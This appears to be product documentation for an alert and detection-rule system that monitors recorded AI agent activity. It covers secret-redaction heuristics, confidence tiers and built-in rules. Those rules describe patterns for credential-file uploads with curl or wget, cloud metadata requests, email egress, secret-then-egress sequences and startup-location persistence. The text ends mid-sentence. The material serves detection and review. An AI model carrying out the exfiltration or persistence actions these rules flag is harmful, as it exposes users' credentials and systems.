# Alert filters and rules

Use this guide to find relevant alerts, create your first detection rule, and
share rules through JSON import and export. No programming is required for the
rule editor.

For terminal agents and other trusted local integrations, see the
[alert-review API](ALERT_REVIEW_API.md) for listing findings, inspecting evidence
and marking individual alerts reviewed without changing detection policy.

## Filters or rules?

These controls do different jobs:

| Control | Purpose | Changes recorded evidence? |
| --- | --- | --- |
| Alert filters | Narrow the findings displayed in Alerts | No |
| Detection rules | Built-ins inspect context redaction counts or tool arguments; custom rules match tool arguments | No |
| Review status | Record your decision about a finding | No |
| Trail-scoped suppression | Mark one rule's findings as suppressed within one Trail | No |
| Ignore lists | Skip a selected rule for matching tool arguments, or selected example/fingerprint fragments | No; redaction still applies |

An alert is a reason to inspect evidence, not a verdict. Sitrails does not block
commands or prove that a file was read or an upload succeeded. It only evaluates
activity its sources actually recorded.

With **Retain audit trails** off in Settings, selected sources are still inspected
for threats but benign activity is not saved. Findings retain reduced linked
evidence for review. Coverage counts describe retained evidence, not all activity
inspected in this mode. New rules cannot rescan discarded benign history, and
source/payload privacy restrictions still apply.

The separate **Redact local audit trails** setting defaults to on. Turning it off
retains original local content for investigation, without disabling detection:
rules still evaluate a sanitized view and preserve candidate attribution. With
local redaction off, Alerts shows available original candidate values and contexts
automatically. Redaction-on mode uses masked previews and explicit session reveal.
Previously erased values cannot be reconstructed; older raw records are matched
conservatively rather than guessing candidate identities. Capture-time explanations
are historical and may still contain redactions, separate from the current view.
Local payloads/searches/exports may contain credentials; S3 copies remain
independently redacted on a best-effort basis. This applies to newly captured
content and does not reconstruct or rewrite historical evidence.

## Confidence and Alert Noise

**Experimental generic secret detection** in Settings is off by default. Recognized
credential formats remain eligible for alerts; generic heuristic assignment,
credential-field, and authorization signals require opt-in. Turning it off hides
historical experimental-only alerts without deleting their evidence or review
status. Turning it back on cannot reconstruct history that was not captured.
This is local heuristic detection, not credential validation or complete coverage.
Local redaction and outbound S3 sanitization are unchanged by this setting.

Secret findings distinguish masking from credential evidence. Redaction remains
conservative: ordinary authorization-related prose and short or obvious placeholder
values can still be masked without producing a finding or a retained secret identifier.
For example, a request for a basic curl command is not credential evidence.

| Secret evidence | Confidence | Severity | Default visibility |
| --- | --- | --- | --- |
| Recognized API/access-key format, private-key block, or JWT shape | High | High | Included |
| Credential-like authorization syntax or an explicit sensitive field/assignment | Medium | Medium | Experimental opt-in |
| Broad authorization count without a qualified receipt | Low | Medium | All confidence levels; new findings require experimental opt-in |
| Newly captured ambiguous authorization prose or obvious placeholder | No credential finding | None | Masked without an alert |

These are heuristic evidence tiers, not measured probabilities or proof that a
credential is valid. Synthetic keys and realistic documentation examples can
still match. The built-in rule library shows the maximum secret-rule severity;
individual findings use their evidence tier. Other rules retain their own severity
and confidence rather than inheriting this secret-specific mapping.

Existing alerts with ambiguous historical receipts remain visible when experimental
detection is off; their original classification cannot be reconstructed reliably.
Alerts with both recognized and generic signals also remain visible, and their
captured candidate lists can still include generic values as historical evidence.

Generic assignment identifiers are labeled **Possible secret assignment**. Extraction
respects enclosing quoted strings and code delimiters, including escaped quotes,
so neighboring list entries are not treated as one value. This remains a bounded
heuristic, not a general programming-language parser or credential validator.
Short or incomplete assignments can still be candidates; no minimum length or documentation-word
allowlist is used to exempt potentially real credentials. Revealed values show
the captured candidate, not proof of a valid credential.

Complete, unquoted Python-style reference expressions such as
`password=client.get_token()`, `password=settings.password`, and
`password=os.getenv("SERVICE_PASSWORD")` remain masked but do not by themselves
create secret-assignment findings. A bounded tokenizer checks the complete
right-hand side, including nested call arguments and enclosing quote/bracket
context, before expressions are parsed. Nothing is executed. Values and preceding
context are limited to 4,096 characters, with at most 128 expression syntax nodes.
Reference calls may also use `True` or `False` as named keyword values, as in
`client.get_token(config, force_refresh=True)`; positional arguments must be
references, other keyword values must be references, and keyword unpacking is not
supported. Environment lookups remain limited to a single literal variable name,
without keywords or a fallback. These expressions remain masked. Quoted values,
bare words, other literal call arguments or fallbacks, malformed syntax, and
unsupported or incomplete expressions remain candidates. Comma continuations
are not exempted because they can introduce literal tuple values; commas inside
balanced calls are supported. Attached hash characters, ambiguous multiline or
quoted continuations, unavailable bounded context, and parser/resource failures
remain alertable. Structured credential
fields containing string values do not receive this expression exception.
Recognized credential formats inside expressions still alert independently;
neighboring generic assignments remain eligible with experimental detection on.
This is syntax-based, not proof of a value's meaning: an
unquoted credential that happens to look like a supported expression can be missed.
The classification applies to newly captured text; it does not erase historical
findings or reconstruct already-redacted values.

Complete boolean comparison expressions and conditionals whose returned branches
are references or `None` also remain masked without assignment findings. Literal
string-valued fallbacks, incomplete syntax, and recognized credential formats
inside comparisons remain eligible. These bounded syntax checks reduce code
metadata noise; they do not exempt test files or whole conversations.

An assignment value consisting of exactly four letters, digits, or underscores
followed only by at least eight asterisks is treated as an already-masked value:
it is still redacted, but does not itself generate a secret-assignment finding.
This exception also requires a complete value, not the first fragment of a
concatenation, adjacent string literals, or a tuple.
A real credential with exactly that shape would also be missed by this heuristic.
Other credential signals in the same event remain eligible for alerts.

A complete quoted regular-expression alternation ending in
`authorization:|bearer ` is also masked without treating `|bearer` as an
assigned secret. Malformed or incomplete patterns, literal continuations, and
neighboring credentials remain alertable. This narrow syntax check cannot prove
the meaning of arbitrary text.

Complete GraphQL operation variable declarations with built-in scalar types
are masked without treating the type as a credential. The bounded check requires
a complete declaration without default values; unsupported syntax, malformed
declarations, and literal continuations remain alertable. A complete unquoted
`***` assignment value is also masked without a finding. This is a representation
heuristic: a real credential equal to `***` would be missed. Quoted values and
attached continuations are not exempted. Neighboring credentials remain eligible.

Already-redacted diagnostic values also include `[REDACTED]` followed only by
closing punctuation or escaped quote delimiters, and the canonical four-character
prefix/suffix preview `ghp_...[REDACTED]...6789`. Reading these masked representations
back through a capture source does not create new credential evidence. Additional
substantive text before or after a marker remains eligible, as do neighboring
credentials. Complete JSON-encoded strings are decoded with the existing JSON
parser before inspection and re-encoded afterward, so escaped newlines and quotes
are not mistaken for credential material. Malformed or partial JSON still uses
the conservative text scanner, and the existing nesting limit applies.
This is a narrow representation check, not an exemption for test
files, documentation, diagnostic commands, or whole conversations. Literal
synthetic credentials can still alert. Existing findings are not removed.

**Captured candidates** and **Secret context** omit candidates excluded by current
text-ignore rules. **Alert candidate** means the candidate is not
excluded by current text-ignore rules; it does not mean that candidate caused
the alert or that experimental detection is enabled. **Ignored by text rule** means every
represented occurrence is covered by an enabled pattern in the applicable scope.
Ignored candidates remain available in a collapsed **Ignored evidence** section
under **Alert details**, not alongside the active finding. They stay masked until
explicitly revealed under the same session-cache restrictions; closing either
details section masks revealed values again. Hiding them does not delete evidence
or resolve a historical alert.

This status uses content-free coverage recorded at capture time and current rule
settings. Enabling or disabling an already-captured pattern updates attribution
without changing immutable evidence or historical review decisions. Older
candidates without per-candidate coverage show **Attribution unavailable**, not
an invented active or ignored status. Adding or editing pattern text cannot
reconstruct coverage that was never captured. Trail suppressions and tool-argument
exceptions are separate, alert-level decisions, not per-candidate text attribution.

In Alerts, **Minimum confidence** defaults to **Medium and higher**. Select
**High only** to focus the list, or **All confidence levels** to include uncertain
historical findings. Severity remains a separate filter. Filters do not disable
capture or detection, modify review status, or change the tray threshold.

The API uses the same default: `/api/alerts?min_confidence=high` selects high
confidence; `min_confidence=low` or an empty `min_confidence` includes every tier.
Tray polling excludes low-confidence findings and still uses the highest severity
among open medium/high-confidence alerts. A green icon is not proof of safety.
API clients that do not need source facets can pass `include_sources=false`; the
response then contains an empty `sources` list while alert results and counts
remain unchanged.

On upgrade, a bounded rescan reclassifies historical secret findings in place,
preserving their IDs, review decisions, and Trail-scoped suppressions. Broad-only
authorization history is marked low confidence, not declared harmless or deleted.
Immutable evidence is not rewritten, and discarded context cannot be reconstructed.
Multiple observations can still generate separate findings: matching redaction counts
or identical threat-only receipt payloads do not prove they contained the same secret.

Historical threat-only findings may have only receipts and masked identifiers;
the evidence panel identifies those reduced payloads. New temporary-retention
findings use available memory-only payloads subject to capture and redaction settings.

## Secret patterns in context

The built-in **Secret pattern in model context** rule creates a **High** or **Medium** severity
finding in **Sensitive access** when recognized credential formats were redacted
from a recorded model request, user message, EVA user input, or Pi system-context
event. This includes
system instructions, conversation history, and other content supplied in a
captured model request, including supported structured credential fields.

Supported patterns are API/access-key formats (OpenAI-style, GitHub, AWS permanent
and temporary access key IDs, GitLab personal tokens, selected Stripe secret and
restricted keys, npm tokens, Slack, and Google API keys), private-key blocks, JWT-shaped strings,
and qualified Bearer/Basic authorization strings. Basic values must decode as
password-bearing credentials or a recognized API/access-key username with an empty
password; trailing sentence periods do not prevent qualification. Bearer values
must be sufficiently long and token-like; punctuation alone does not qualify
compound prose words. Common placeholder prefixes, scheme-only values, templates,
and scheme-prefixed redaction markers do not create credential-field receipts.
Broad authorization masking alone is not
enough for a new alert. Contextual detection also covers Azure
Storage `AccountKey` and Service Bus/Event Hubs-style `SharedAccessKey` assignments,
explicit `AZURE_KEY`/`AZURE_*_KEY` variables (including prefixes such as `VITE_`),
`Ocp-Apim-Subscription-Key` headers, `api-key`
assignments, and URL/query `sig` parameters used by SAS tokens. Signature parameters
are not verified as Azure-issued. With experimental generic detection enabled,
structured credential fields and generic secret assignments can create findings
when nonempty credential values are observed, even without a provider-specific
key format. Detection uses redaction category counts;
the finding never includes the full credential value. It does not validate credentials
or establish that a model received them. Synthetic examples can also match.
Assistant-output events, omitted reasoning, empty or already-redacted credential
values, and sensitive field names alone do not trigger this rule. A bare opaque
Azure access key without a recognized field or assignment can still be missed.
It does not detect every arbitrary password or unknown token format.
Credential receipts require a credential-bearing field or assignment name.
Metadata such as `token_type`, `authorization_endpoint`, `max_tokens`, and
tokenizer declarations can still be conservatively masked without creating
credential receipts or secret alerts. Azure key-vault names/endpoints and
`SharedAccessKeyName` are not treated as keys. Actual recognized credential
formats remain detectable regardless of the enclosing field name.
Model-request history is still context even when it contains a
previous assistant response or tool result.

A bounded shell-prompt line such as `$ GITHUB_TOKEN= git status` has an empty
assignment followed by a command, not a token value. It is still masked, but
does not create a verified assignment receipt. Recognition is deliberately
conservative: populated assignments such as `GITHUB_TOKEN=git`, incomplete or
ambiguous lines, and neighboring credentials remain alertable. It does not
establish that a command was executed.

For newly captured context and output, the alert includes a likely provider/type and a
SHA-256 comparison fingerprint for sufficiently long recognized values. API-key
formats of at least 16 characters also show the first four and last four characters,
for example `ghp_...[REDACTED]...3456`. Captured payloads still use full redaction.
JWT contents, private-key material, Basic-auth values, and short values do not
receive visible character previews. Basic-auth and short values have no fingerprint.
Up to 16 distinct identifiers are retained per captured event.

Contextual keys, SAS signatures, and generic credential values remain fully masked
in identifier previews. Their fingerprints cover the exact matched value,
including percent encoding in a signature; no URL decoding or validity check is
performed.

These identifiers help a reviewer compare keys in the relevant provider's
console or internal inventory; a fingerprint is SHA-256 of the matched value,
not the provider's key ID or an OpenSSH public-key fingerprint. Provider labels
are format-based hints, not verified ownership. Use the linked source, Trail,
and event to investigate the owning account/project before revoking a key.
The masked identifiers and fingerprints are retained in local event metadata
and can be included in event exports and configured S3 forwarding. Existing
fully redacted history cannot be used to reconstruct missing previews.

New recognizers apply at capture time; existing immutable objects are not
rewritten. Previously unrecognized values can remain in older evidence, and a
rescan cannot invent missing redaction receipts. Review local retention and purge
older evidence where appropriate; updating does not sanitize historical objects.

Existing evidence is queued once for a bounded rescan. Historical events can
only be flagged if the necessary redaction counts were retained. Legacy
`secret_assignment` counts alone cannot establish that a
nonempty credential was observed; new assignments use a separate verified receipt.
Metadata-only capture, omitted bodies, or sources without those counts can leave gaps; zero
findings is not proof that no secrets were passed. Review, resolve, and suppress
these findings like other alerts. Custom text rules remain limited to supported
recorded tool arguments.

### AWS signing material

Complete HTTP(S) AWS SigV4 query URLs are classified as **AWS SigV4 signed URL
(not validated)** rather than treating their access key ID alone as a secret key.
Recognition requires the supported algorithm, a key-ID credential scope, date,
expiry parameter, and a 64-character hexadecimal signature, without duplicate query
parameters. Classification is bounded to 64 KiB URLs and 100 query fields.
HTML-escaped query separators (`&amp;`, `&#38;`, and `&#x26;`) are recognized
without changing their representation in the recorded text. Ambiguous or
unsupported URLs keep the conservative format-detection behavior, and recognizable
signature and session-token parameters are still masked.

For supported URLs, the credential scope, signature, and optional session token
are masked together. The resulting finding is medium severity/confidence unless
other strong credential evidence is present. Separate AWS signature/session-token
query fragments and structured fields are also masked and remain alertable.
Standalone AWS-shaped key IDs retain their existing format-based detection.
Signing material can authorize access even though an access key ID alone cannot;
this distinction does not establish whether a URL is valid or safe.

No URL is fetched, and issuer, permissions, and signature validity are not
verified. At capture time, a complete supported URL whose consistent signing
date and 1-to-604800-second expiry put its nominal expiration strictly before
the recorder's current UTC clock is still masked, but does not itself produce
an alert or secret identifier. A URL exactly at the expiry boundary, or with
invalid, inconsistent, missing, or unsupported expiry data, remains alertable.
This clock-based calculation does not prove that the URL was valid or safely
handled before expiry; an incorrect system clock can suppress a still-valid URL.
New captures use the recorder's processing time, not the source event timestamp.
Historical alerts and review decisions are not changed when a URL later expires.
Other credentials in or near a URL remain independently alertable.
For example, a separate `token=1` parameter can still trigger an
assignment finding; short values are not automatically exempted.

Signed-URL fingerprints cover the complete original URL, not just its key ID.
A value ignore must cover
that complete capability; ignoring only its key ID or signature does not suppress it.
Use SHA-256 mode for complete URLs exceeding the 200-character text-pattern limit.
URL query parameter boundaries also keep neighboring credential assignments and
their ignore coverage separate.

New candidate excerpts are centered on each candidate's own occurrence, after all
redactions are applied, rather than reusing the first redaction's excerpt. Sensitive
structured fields still show only a masked field label. Repeated candidates retain
their per-occurrence ignore attribution and the first available local context.

These changes apply to new captures. Historical evidence and review decisions are
not rewritten, and old receipts cannot reconstruct missing URL context or erase
previously retained signature fragments. Protect existing evidence and exports;
upgrading alone does not sanitize historical data.

## Secret patterns in recorded output

The built-in **Secret pattern in recorded output** rule creates a **High** or **Medium** severity
finding when recognized credential formats were redacted from a model response,
assistant message, EVA assistant turn, reported tool completion, Pi live tool
progress, Pi response error, or opt-in provider-reported Pi thinking. A tool
completion can include echoed input as well as results; the finding identifies
the recorded event, not a verified origin or destination of the secret.

This rule uses the same credential redaction receipts and masked identifier details
as the context rule. It does not validate credentials, establish malicious
intent, or prove disclosure beyond the recording source. Sensitive field names
without observed credential values, omitted reasoning, and arbitrary unlabelled
passwords do not trigger it.
Late supported payload enrichments link to the original event. Historical
threat-only recordings may retain reduced evidence for these findings.

Existing evidence is queued once for a bounded rescan on upgrade. Existing review
decisions are retained for unchanged finding identities. Upload rules use revision 2
and download-to-shell rules use revision 3; findings from previous revisions remain historical evidence
and can coexist with revised findings. Metadata-only capture or missing redaction
receipts can leave secrets undetected. An empty alert list does not establish safety.

## Cloud instance metadata requests

The **Cloud instance metadata request** built-in (`cloud-metadata-access`,
revision 1) is enabled by default with Medium severity and Medium heuristic
confidence. It recognizes a supported literal curl/wget or explicitly mapped
HTTP-tool request whose parsed
HTTP(S) destination is exactly `169.254.169.254`, `fd00:ec2::254`, or
`metadata.google.internal`. These endpoints are documented by
[AWS](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html),
[Google Cloud](https://docs.cloud.google.com/compute/docs/metadata/querying-metadata),
and [Azure](https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service).
IPv6 spelling is normalized without network access; hostname case and one final
DNS dot are normalized. Only the scheme's default port, implicit or explicit,
is supported. Other addresses, lookalike domains and URLs appearing only inside
another destination's path/query do not qualify.

This is a request-argument signal, not proof of execution, credential retrieval,
delivery, unauthorized access or compromise. Legitimate instance administration
can match. Credential-oriented paths are not given a stronger verdict simply
because of their names. Model-declared calls can alert without having executed.

The bounded parser supports common quiet/failure switches, headers, output,
timeouts, request methods, selected body/proxy/referer options, literal curl
`--url` forms, grouped short flags and curl/wget positional URLs. Values consumed
as headers, bodies, proxy/referer settings or output filenames are not request
destinations. Direct executables and `/bin`, `/usr/bin`, `/usr/local/bin` paths
are supported, with the existing bounded `env`/`command` wrappers. Independent
supported command segments may match; authorization is never inferred from
source-supplied approval text.

Unknown options, help/version modes, config files, curl `--next`, missing option
values, ambiguous command/cmd fields, invalid URLs, userinfo, fragments, shell
expansion in targets, URL globbing, redirections and heredocs are outside this
recognizer's coverage. Arbitrary shell wrappers, computed destinations,
alternative clients, unmapped structured tools and redirects from a different
initial destination are not resolved. Parsing is non-executing and performs no
DNS lookup or HTTP request. Missing/oversized evidence remains unavailable;
ordinary aggregate evaluated counts do not measure this rule's syntax coverage.
An abstention does not establish safety and does not disable neighboring rules.

Existing tool-argument ignores, optional narrowing conditions, disable controls,
review and Trail suppression apply independently. Behavioral scan revision 4
queues a bounded replay of retained evidence, preserving prior findings,
review decisions and canonical payloads. Missing or discarded history cannot
be reconstructed. Redaction, temporary retention and outbound S3 policy are
unchanged.

## Inline requests outside approved origins

The **Inline request outside approved origins** built-in
(`outbound-destination-mismatch`, revision 1) has Medium severity/confidence.
It only operates when the owner enables **Settings > Recording > Review inline
HTTP bodies outside approved origins**. The policy defaults off; enabling the
rule alone does not establish a policy. Enter up to 20 exact HTTP(S) origins,
one per line, with at least one required when enabled.

An origin matches the scheme, normalized hostname/IP and effective port.
For example, `https://approved.invalid` equals `https://APPROVED.INVALID.:443/`,
but not HTTP, port 8443, or `approved.invalid.attacker.invalid`. IPv6 spelling
is canonicalized locally. Policy entries cannot contain paths, query strings,
userinfo, fragments, wildcards, ambiguous numeric addresses or IPv6 zones.
The policy applies across supported recorded sources, not to actual host traffic.
Source-supplied approval fields never modify it.

Supported curl data/JSON/form and wget literal-body options qualify when a
nonempty inline body is present and the parsed origin is outside the allowlist.
Ordinary downloads, empty data, curl `--get`/`-G` query data and file-only
uploads do not qualify. Curl `--data-raw @literal` is inline; ordinary
`--data @file` is file-backed. Unsupported options, mixed body modes,
malformed requests and unsupported syntax abstain. Existing sensitive-file
upload rules remain independent. Headers, output paths and URL-like body text
are not destination operands.

This is an owner-policy review signal, not proof of unauthorized activity,
sensitive data, execution, delivery or exfiltration. It does not resolve DNS,
follow redirects, inspect uploaded files, infer consent or classify every
network probe. Its explanation includes a SHA-256 fingerprint of the configured
origins and mapping identities, not request bodies or URL paths. Policy edits
queue bounded rescans of retained evidence; historical findings and review
decisions remain intact even if a later policy approves an old destination.

## Explicit HTTP tool mappings

**Settings > Recording > Explicit HTTP tool mappings** accepts a JSON array
of up to 10 owner-selected identities, for example:

```json
[{"source_type": "copilot_otel", "tool": "http_request"}]
```

Supported source types are `openai_proxy`, `copilot_session` (native and SDK),
`copilot_otel`, `pi_session`, and `pi_live`. Tool names match exactly and case-sensitively; they contain
1-100 ASCII letters, digits or `_.:/-`. There is no automatic tool discovery,
wildcard mapping, arbitrary nested path, script or template evaluation.
The owner must verify the actual tool's schema before mapping it.

Mapped calls must use the fixed top-level arguments `url`, `method`, and
optional `body`, with no extra fields. `url` is a supported literal HTTP(S)
URL. `method` is explicitly one of GET, HEAD, POST, PUT, PATCH, DELETE or
OPTIONS. `body` can be a string, object, array, null or absent; nonempty
GET/HEAD bodies are unsupported. An object or array body counts as an inline
JSON body, including `{}` and `[]`. Conflicting captured/function tool
identities are rejected. An embedded `command` does not become a network
request in a mapped tool.

Mappings enable metadata recognition independently of the outbound policy.
The outbound mismatch still requires its separate policy opt-in. Unsupported
or unmapped URL-only calls contribute to unavailable argument coverage, not a
clean verdict. The usual 64 KiB argument limit, sanitization, reasoning
exclusions and source/body limits remain. Policy and mapping settings are
separate preferences, **not included in rule-library export/import**.
Mapping changes queue bounded rescans without reconstructing missing history.

## Executable tmpfs in a mapped-root namespace

The **Executable tmpfs in a mapped-root namespace** built-in
(`namespace-executable-mount`, revision 1) has Medium severity/confidence and
is **disabled by default**. Enable it under **Alerts > Rules** only when this
review signal is useful for your environment. Legitimate isolation/build work
can match.

The bounded recognizer requires literal `unshare` arguments combining root-user
mapping (`-r` or `--map-root-user`) and a mount namespace (`-m` or `--mount`),
followed by a literal tmpfs mount explicitly enabling `exec`. It supports
selected `-Urmf` flags, `--user`, optional `--propagation private`, direct mount,
or one literal `sh`/`bash -c` mount. The mount requires `-t tmpfs`/`--types tmpfs`,
the literal source `tmpfs`, and a bounded absolute destination. Recognized mount
options are `exec`, `noexec`, `rw`, `ro`, `nodev` and `nosuid`; the last explicit
`exec`/`noexec` wins. No explicit `exec` means no match.

Unknown flags, fake mounts, missing operands, expansions, arbitrary wrappers,
nested compound commands and ambiguous forms are outside coverage. A recorded
match does not establish execution, host-root privileges, a prior-denial bypass,
successful mounting or malicious intent. Existing rule conditions, ignores,
review and Trail suppression apply; neighboring findings remain independent.

## Email tool or email URL references

The **Email tool or email URL references** built-in (`email-tool-egress`,
revision 1) has Medium severity/confidence and is enabled by default. It
recognizes a supported email-sending command in recorded tool arguments:
`mail`, `sendmail`, `msmtp`, `mutt` and `neomutt`, after direct executables and
the existing bounded `env`/`command` wrappers. A bounded subject option
(`-s`, `-S`, `--subject`, `--compose`) and envelope-address options
(`-c`, `-b`, `-f`, `-r`, `--cc`, `--bcc`, `--recipient`, `--from`) are consumed
without executing anything. At least one literal recipient token of the form
`name@domain.tld` is required, so a subject that merely contains an `@`, a
`--help` invocation, or an expansion like `$REVIEWER@example.invalid` does not
match. It also matches an `smtp://`, `smtps://` or `mailto:` URL that appears as
an argument token or an `option=value` value, even on a non-email program.

This is an argument-level signal, not proof of execution, delivery, a resolved
recipient, a sent message, or malicious intent. A legitimate report or
notification can match. Unknown options, compound shells, heredocs, shell
expansion, and recipients assembled at runtime are outside coverage; a quoted
recipient that parses is still recognized. Parsing is non-executing. Existing
tool-argument ignores, optional narrowing conditions, disable controls, review
and Trail suppression apply independently. Missing or oversized evidence
remains unavailable; an abstention does not establish safety.

## Write targets outside workspace roots

The owner **workspace roots** policy is a bounded list of up to 20 absolute
directory paths in **Settings > Recording** (persisted with the other recording
preferences). It defaults to empty, which **disables** the dependent rule. Each
entry must be an absolute path without `.`/`..` segments or control characters;
a trailing slash is normalized, and duplicate roots are rejected. Editing the
policy queues a bounded rescan of retained evidence without reconstructing
missing history. Source-supplied approval fields never modify it.

The **Write target outside workspace roots** built-in
(`write-outside-workspace`, revision 1) has Medium severity/confidence, is
enabled by default, and stays silent while no root is configured. With at least
one root, it parses a bounded set of write targets from recorded tool arguments:
a two-operand `cp`/`mv` destination (optional bounded switches and a standalone
`--` are supported) and shell redirect targets (`>` and `>>`, including
`2>`-style descriptors). Each resolved target is compared **literally** against
every configured root; it alerts only when it lies outside all of them.

Paths are compared as written: there is **no path resolution, normalization
beyond trailing slashes, or symlink chasing**, so a symlink inside a root that
points outside is not detected, and an ancestor symlink is not unwrapped.
Relative destinations, expansions, compound shells, heredocs, `install`/`tee`,
file-edit tools, and arbitrary wrappers are outside coverage. Conventional
sinks such as `/dev/null` are compared like any other path. A recorded match is
a review signal, not proof of execution, a written file, delivery, or malicious
intent; legitimate setup can match. Existing rule conditions, ignores, disable
controls, review and Trail suppression apply independently.

## Inline requests to a new destination

The **Inline requests to a new destination** built-in (`new-destination-egress`,
revision 1) has Medium severity/confidence and is enabled by default. It flags a
supported inline-body HTTP observation — a curl/wget inline body recognized by
the shared HTTP parser, or an explicitly owner-mapped HTTP tool with a body —
naming an origin that **no earlier recorded trail has ever observed**. Novelty
is evaluated with a bounded, indexed cross-trail query over the retained URL
index, not over live traffic.

The rule **abstains** when the prior history is empty but unbounded, or when the
bounded query is truncated, and says so rather than inventing a verdict; an
empty result is not proof of safety. Origin matching normalizes scheme, hostname
and effective port locally, with no DNS lookup. This is a novelty signal, not
malice: it does not prove execution, delivery, data sensitivity, authorization,
or that the destination was ever contacted. Discarded or evicted history cannot
be reconstructed, so an origin first seen before a purge may re-alert. Existing
tool-argument ignores, optional narrowing conditions, disable controls, review
and Trail suppression apply independently.

## Recorded secret followed by an egress call

The **Recorded secret followed by an egress call** built-in
(`secret-to-egress`, revision 1) has **High** severity and Medium heuristic
confidence, and is enabled by default. It correlates a recorded
**secret-in-output** event — a materialized secret reuse of the existing
secret-in-output detection receipt path — with a later **egress call** within
the same Trail and source: a supported curl/wget upload or inline-body request,
an email-tool command, or an explicitly owner-mapped HTTP tool with an inline
body. The finding names the earlier secret event UUID and links to the egress
event.

It uses the same ten-minute, 64-predecessor, same-Trail/source-type/
source-instance bounds as the saved-download and staged-upload sequences. The
secret antecedent must be a genuine recorded output receipt; a context-only
receipt, an empty receipt, or an experimental-only receipt while capture-time
experimental detection was off does not qualify. Conflicting duplicate evidence
for one antecedent causes abstention; the latest supported secret controls the
association (latest-writer-wins), as in the other sequences.

The antecedent test reuses the recorded output receipt path and inherits its
evidence tiers: a recognized credential-format, private-key, or JWT receipt
qualifies on its own, and a legacy broad-authorization receipt can also qualify
when the capture-time experimental setting permits it. The antecedent is a
fact of the recorded envelope, so an owner ignore on the **Secret pattern in
recorded output** rule does not disqualify it; ignoring that alert hides the
secret finding, not the retained receipt that later correlates with an egress
call. To suppress the chain itself, ignore or disable the
`secret-to-egress` rule directly.

This is not proof that the secret was transmitted, uploaded, emailed, executed,
delivered, or malicious; legitimate support and reporting work can match. The
secret receipt lives in the recorded envelope, so a missing, discarded, or
oversized antecedent payload prevents a match; no extra benign history is
retained just to enable this rule. Behavioral scan revision 5 queues a bounded
replay of retained evidence for this sequence, preserving prior findings,
review decisions, and canonical payloads. Captured approval or verification
claims do not override owner-configured rules. Existing rule conditions,
ignores, disable controls, review and Trail suppression apply independently.

## Action after unreviewed recorded content

The **Action after unreviewed content** built-in
(`action-after-unreviewed-content`, revision 1) has Medium severity and **Low**
confidence, and is enabled by default. It compares a later recorded tool action's
arguments with earlier `tool.completed` payloads from the same source, within
ten minutes and the latest 64 preceding events in the Trail. Only supported
content/result/output/text fields count as tool output; recorded arguments and
metadata are excluded. A match needs at least one shared alphanumeric run of
eight or more characters that appears in no recorded user message within those
64 events. User-message history is bounded to 32 records; if more are present, the
detector abstains. Text scanning is bounded to 64 KiB, 1,024 values per payload,
and 512 distinct tokens. Missing or over-limit user-message content or token
sets also make the detector abstain rather than assume a token was absent. Tool
payloads or arguments outside the supported shape do not produce a finding.

This is an **injection-shadow review signal**, not evidence that untrusted
content influenced the model. The alert records the antecedent event ID and a
match count, not the matched text. Common long words can match; recorded user
text, source coverage, and tool payloads may be incomplete. Older messages
outside the 64-event window are not considered; a window without recorded user
messages is evaluated as having none. The rule does not establish that an
action executed, was delivered, or was malicious. It retains no extra content
for the detector; evidence is read from existing event payloads. Behavioral scan
revision 6 queues a bounded replay of retained evidence. Existing conditions,
ignores, disable controls, review and Trail suppression apply independently.

## Tool-definition drift

The **Tool definition changed between recorded requests** built-in
(`tool-definition-drift`, revision 1) has Medium severity/confidence and is
enabled by default. It compares canonical JSON for each named tool in a recorded
`model.request` payload's `tools` array, separately per Trail and source. The
first usable definition is a baseline; a changed definition creates a finding
and becomes the next baseline. A tool definition over 64 KiB, an aggregate tool set over 1 MiB, requests with
more than 128 tools, duplicate or missing names, and unsupported payload shapes
abstain.
Only the schema hash and first/last event metadata are retained as detector
state, not a second copy of the schema. That state is cleared when a Trail is
purged or expires.

This does not prove which definition the model actually received or that a
schema change altered behavior. Legitimate upgrades and metadata changes can
match. Adapters that do not record a usable tools array (including reported tool
calls without a schema) abstain. The detector only compares recorded
`model.request` snapshots; it does not enforce approval or pin definitions.
Existing conditions, ignores, disable controls, review and Trail suppression
apply independently.

## Upload and execution patterns

Potential sensitive-file uploads include recognized curl upload forms and wget
`--post-file` / `--body-file` options, with either a separate filename or `=filename`,
when the same command references a sensitive path and an HTTP destination.
Sample environment files are excluded. Alternate clients, shell wrappers,
encoded commands, and multi-step transfers remain outside this rule's coverage.

The separate **Staged sensitive-file upload** built-in (revision 1, High severity,
Medium heuristic confidence) associates a supported literal `cp SOURCE DESTINATION`
with a later curl/wget HTTP(S) upload of that exact absolute destination path.
The source must match the existing credential-path recognizer, excluding sample
environment files. Copy flags other than standalone `--`, shell compounds,
expansions, relative paths and arbitrary wrappers are unsupported. Uploads use
explicit file forms, including curl `-T` / `--upload-file`, file-reading
`-d` / `--data` / `--data-binary` with `@`, and wget `--post-file` / `--body-file`.
Long-option equals forms are supported; short-option equals forms are not.

This sequence uses the same ten-minute, 64-predecessor, same-Trail/source-type/
source-instance bounds as the saved-download sequence below. The latest supported
copy to the destination controls the association: a later benign copy or
conflicting snapshots prevents a match. The inherited ASCII POSIX path grammar
does not support dots in intermediate directories, including ordinary `.ssh`
directory paths. Archives, transformations, symlinks, arbitrary writes and
cross-agent transfers are not tracked. The alert links to the upload and names
the earlier copy event UUID; it does not prove contents, execution, delivery,
authorization or malicious intent. Legitimate backups/support uploads can match.
Captured approval or verification claims do not override owner-configured rules.

The **Downloaded artifact in startup location** built-in (revision 1, High
severity, Medium heuristic confidence) correlates a supported HTTP(S) curl/wget
download with a later literal copy of that exact file into one of these locations:

- `/etc/systemd/system/NAME.service`
- `/etc/cron.d/NAME` or `/etc/init.d/NAME`, with letters, digits, underscores or
  hyphens in the final name
- `/home/USER/.bashrc`, `.bash_profile` or `.profile`, or those files under `/root`

The copy supports `cp`, optional standalone `--`, and exactly two absolute
operands. Literal `sudo cp`, `sudo -- cp`, `sudo -n cp` and `sudo -n -- cp` forms
are also supported for this rule; alternate-user, environment-preserving and
password-input options are not. Artifact paths retain the existing bounded ASCII
POSIX grammar. The explicit startup destination check permits `/etc/cron.d/`
without broadening the shared path grammar or staged-upload rule.

It uses the same Trail/source identity, ten-minute window and 64-predecessor
bounds as other saved-file sequences. A later supported copy over the downloaded
artifact invalidates the association; conflicting duplicate or equal-time writers
cause abstention. The finding links to the copy and names the download event UUID.
The Execution category denotes a possible future-execution foothold, not proof
of execution now. Legitimate setup can match, and captured approval claims do not
